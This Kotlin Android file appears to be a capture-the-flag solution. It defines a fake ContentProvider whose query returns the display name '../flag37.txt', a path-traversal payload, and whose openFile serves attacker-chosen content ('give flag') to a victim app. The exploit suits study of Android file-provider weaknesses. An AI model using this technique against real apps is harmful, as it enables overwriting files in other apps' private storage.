package com.example.gghhj

import android.content.ContentProvider
import android.content.ContentValues
import android.database.Cursor
import android.database.MatrixCursor
import android.net.Uri
import android.os.ParcelFileDescriptor
import android.util.Log
import java.io.ByteArrayInputStream
import java.io.InputStream

class FakeFileProvider : ContentProvider() {

    override fun  onCreate(): Boolean {
        Log.i("content", "provider triggered")
        return true
    }

    override fun query(
        uri: Uri,
        projection: Array<out String>?,
        selection: String?,
        selectionArgs: Array<out String>?,
        sortOrder: String?
    ): Cursor? {

        val matrix = MatrixCursor(arrayOf("_display_name", "_size"))
        matrix.addRow(arrayOf("../flag37.txt", 1337L))
        return matrix
    }

    override fun getType(uri: Uri): String? =
        "text/plain"

    override fun openFile(uri: Uri, mode: String): ParcelFileDescriptor {
        val pipe = ParcelFileDescriptor.createPipe()
        val output = ParcelFileDescriptor.AutoCloseOutputStream(pipe[1])

        output.write("give flag".toByteArray())
        output.close()

        return pipe[0]
    }

    override fun insert(uri: Uri, values: ContentValues?): Uri? = null
    override fun delete(uri: Uri, selection: String?, selectionArgs: Array<out String>?): Int = 0
    override fun update(uri: Uri, values: ContentValues?, selection: String?, selectionArgs: Array<out String>?): Int = 0
}

